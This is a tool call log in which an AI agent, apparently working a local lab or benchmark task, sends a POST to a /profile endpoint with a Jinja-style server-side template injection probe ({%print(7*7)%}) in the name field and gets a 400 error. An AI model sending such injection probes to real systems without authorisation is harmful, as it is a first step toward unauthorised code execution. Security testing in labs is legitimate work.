# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-10
- **Identifier**: post_profile_packet_print_ssti
- **Call ID**: 3JDPetbPmJCTJ6WgBqhm2xYuYod

## Parameters

Parameter generation took **20.59s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "identifier": "post_profile_packet_print_ssti",
  "params": {
    "https": "auto",
    "timeout": 10,
    "redirect-times": 0,
    "show-request": "yes"
  }
}
```

<|TOOL_PARAM_packet_cfHUq|>
POST /profile HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI
Content-Type: application/x-www-form-urlencoded
Content-Length: 55

name={%print(7*7)%}&lastname=Doe&email=test@test.com
<|TOOL_PARAM_packet_END_cfHUq|>
``````````

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
packet: |-
    POST /profile HTTP/1.1
    Host: 127.0.0.1:32848
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
    Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI
    Content-Type: application/x-www-form-urlencoded
    Content-Length: 55

    name={%print(7*7)%}&lastname=Doe&email=test@test.com
redirect-times: 0
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:32848/profile (https=false)
[info] request packet (370 bytes):
POST /profile HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI
Content-Type: application/x-www-form-urlencoded
Content-Length: 52

name={%print(7*7)%}&lastname=Doe&email=test@test.com
[info] remote 127.0.0.1:32848 is open
[info] dns: 95ns, connect: 1.041754ms, server: 10.085923ms, total: 12.370941ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 167)
[info] request packet [size:370] saved to /home/djx/yakit-projects/temp/http-request-1201265797.txt
[info] response packet [size:422] saved to /home/djx/yakit-projects/temp/http-response-3398912386.txt
[info] response packet (422 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 05:59:49 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 167

<!doctype html>
<html lang=en>
<title>400 Bad Request</title>
<h1>Bad Request</h1>
<p>The browser (or proxy) sent a request that this server could not understand.</p>

``````````

## STDERR

(empty)
